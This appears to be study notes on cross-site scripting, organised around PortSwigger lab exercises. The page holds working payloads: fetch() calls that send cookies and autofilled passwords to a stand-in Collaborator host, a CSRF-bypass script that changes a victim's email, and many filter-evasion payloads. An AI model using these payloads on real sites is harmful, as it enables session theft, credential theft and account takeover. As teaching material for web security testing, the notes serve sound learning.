[Home](../README.md) / [OWASP](README.md)

# 11. Cross-site scripting (XSS)

> **In plain words:** An attacker's script runs inside a website that the victim trusts.

**On this page:** [What it is](#what-it-is) · [Types of XSS](#types-of-xss) · [Impact](#impact) · [Ways to use XSS](#ways-to-use-xss) · [XSS contexts](#xss-contexts) · [Mitigation](#mitigation)

## What it is

An attacker gets their own JavaScript into a web page. The victim's browser runs it as if it came from the site.

## Types of XSS

| Type | Where the script comes from | Path |
|---|---|---|
| Stored | Saved on the server, for example in a comment | Every visitor to the page runs it |
| Reflected | Sent in a request and returned straight away | Request → server → response → browser runs it |
| DOM-based | Handled by unsafe JavaScript in the browser | Request → JavaScript reads input → unsafe output → browser runs it |

### Reflected and DOM-based compared

| | Reflected XSS | DOM-based XSS |
|---|---|---|
| Where it happens | On the server | In the browser |
| Payload in the HTML response | Yes | Usually not |
| Seen by server logs or a WAF | Yes | Often not, for example after `#` in a URL |
| Common sources | Request parameters | `location.search`, `location.hash` |
| Detection | Easier | Harder |

DOM-based XSS has its own page: [12. DOM-based XSS](12-dom-based-xss.md).

## Impact

- Stolen data
- Actions performed as the victim
- Account takeover
- Control of the victim's browser session on that site
- Malware delivery
- Defaced pages
- Social engineering
- Redirects to other sites

## Ways to use XSS

### Steal cookies

The script sends the victim's session cookie to the attacker, who then uses it. It has limits:

- The victim may not be logged in.
- `HttpOnly` cookies cannot be read by JavaScript.
- The session may be tied to an IP address.
- The session may expire first.

**Lab steps**

1. Post a comment with this payload:

```html
<script>
fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: document.cookie});
</script>
```

2. When someone views the comment, their cookie appears in Collaborator.
3. Reload the home page, intercept the request and replace your session cookie with the stolen one.

### Capture passwords

Some password managers fill in login fields automatically. A fake field can read the value. This works only if the victim's password manager fills it in.

1. Post this as a comment:

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```

2. Check Collaborator for the username and password.

### Bypass CSRF protection

CSRF tokens do not stop XSS, because the script can read the token from the page.

1. Log in and confirm that the email change form uses a CSRF token.
2. Post this comment. Anyone who views it has their email address changed:

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.send('csrf='+token+'&email=test@test.com');
}
</script>
```

3. With a new email address, the attacker can request a password reset.

## XSS contexts

The right payload depends on:

- **Where** your input appears in the response.
- **What checks** or changes the app applies to it.

### i. Between HTML tags

Add a tag that runs JavaScript:

```html
<script>alert(document.domain)</script>
<img src=1 onerror=alert(1)>
```

#### Most tags and attributes blocked

1. Search for `<img src=1 onerror=print()>` and confirm it is blocked.
2. Send the request to Intruder and set the search value to `<§§>`.
3. Paste the tag list from the [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet). `body` returns 200.
4. Change the value to `<body%20§§=1>` and paste the event list. `onresize` returns 200.
5. Put this on the exploit server and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

#### Only custom tags allowed

A made-up tag can still have an event. The `#x` at the end of the URL moves focus to the tag, which runs the script.

1. The basic tag:

```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>
```

2. Put this on the exploit server and deliver it:

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x';
</script>
```

#### Event handlers and `href` blocked

1. Use Intruder to find the allowed tags.
2. Use an SVG animation to set the link address. The text "Click me" encourages the user to click:

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

3. URL-encode it and place it in the `search` parameter.

#### Some SVG tags allowed

1. Test tags with Intruder. `<svg>`, `<animatetransform>`, `<title>` and `<image>` return 200.
2. Test events with `<svg><animatetransform%20§§=1>`. Only `onbegin` returns 200.
3. Open this URL:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search="><svg><animatetransform onbegin=alert(1)>
```

### ii. Inside HTML attributes

Close the attribute and the tag, then add a script:

```html
"><script>alert(document.domain)</script>
```

If angle brackets are blocked, add a new event to the same tag. The final `x="` repairs the remaining HTML:

```html
" autofocus onfocus=alert(document.domain) x="
```

#### Angle brackets encoded

1. Search for some text and find it inside double quotes in the response.
2. Use this payload. Moving the mouse over the search box triggers the alert:

```html
"onmouseover="alert(1)
```

#### Stored XSS in a link

1. The comment form has a **Website** field, which becomes the link on your name.
2. Enter `javascript:alert(1)` as the website.
3. Clicking your name runs the script.

#### Canonical link tag

A canonical link tells search engines which version of similar pages is the main one. If the URL is copied into this tag:

1. Open the page with:

```text
/?%27accesskey=%27x%27onclick=%27alert(1)
```

2. Press the access key:
   - Windows: `Alt+Shift+X`
   - macOS: `Ctrl+Alt+X`
   - Linux: `Alt+X`

### iii. Inside JavaScript

#### Close the script

If your input appears inside a script block, close it and start a new one:

```html
</script><img src=1 onerror=alert(document.domain)>
```

This works because the browser reads the HTML first and the JavaScript second.

1. Search for text and confirm it appears inside a `<script>` block.
2. Send `test'payload`. The quote is escaped with a backslash.
3. Send `</script><script>alert(1)</script>` instead.

#### Break out of a string

Close the string, run your code and keep the rest valid:

```javascript
'-alert(document.domain)-'
';alert(document.domain)//
'+alert(1)+'
```

#### Quotes escaped, backslash not escaped

1. Send `test'payload`. The quote becomes `\'`.
2. Send `test\payload`. The backslash is not changed.
3. Send this. Your backslash cancels the one the app adds:

```javascript
\'-alert(1)//
```

#### Some characters blocked

`throw` can pass a value to a function without brackets:

```javascript
onerror=alert;throw 1
```

The lab payload uses the same idea, with a comment in place of the blocked space:

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=5&'},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```

- An arrow function holds the `throw` statement.
- It is assigned to `toString` on `window`.
- Converting `window` to text runs it. Click **Back to blog** to see the alert.

More: [XSS without parentheses](https://portswigger.net/research/xss-without-parentheses-and-semi-colons).

### iv. Using HTML encoding

Inside an event such as `onclick`, the browser decodes HTML before running the JavaScript. An encoded quote can therefore pass a filter:

```html
&apos;-alert(document.domain)-&apos;
```

**Lab steps**

1. Post a comment with a website address and find it inside `onclick` in the response.
2. Use this as the website:

```text
http://foo?&apos;-alert(1)-&apos;
```

3. Clicking the name triggers the alert.

### v. Inside template literals

JavaScript text inside backticks can contain expressions, so no quotes are needed:

```javascript
${alert(document.domain)}
```

1. Search for text and confirm it appears between backticks.
2. Search for `${alert(1)}`.

### vi. Client-side template injection

*My notes have only the heading for this topic. See the AngularJS example in [DOM-based XSS](12-dom-based-xss.md).*

## Mitigation

- Encode output before displaying it.
- Validate input against allowed values.
- Avoid unsafe functions: `innerHTML`, `document.write` and `eval`.
- Use safe ones, such as `textContent`.
- Do not trust `location` or `document.referrer`.
- Use templates that escape automatically.
- Add a [Content Security Policy](12a-content-security-policy.md).
- Set `HttpOnly` and `Secure` on cookies.
- Sanitize input on both the server and the client.
- Avoid inline JavaScript.

---

Previous: [10. Server-side request forgery (SSRF)](10-ssrf.md) | Next: [12. DOM-based XSS](12-dom-based-xss.md)
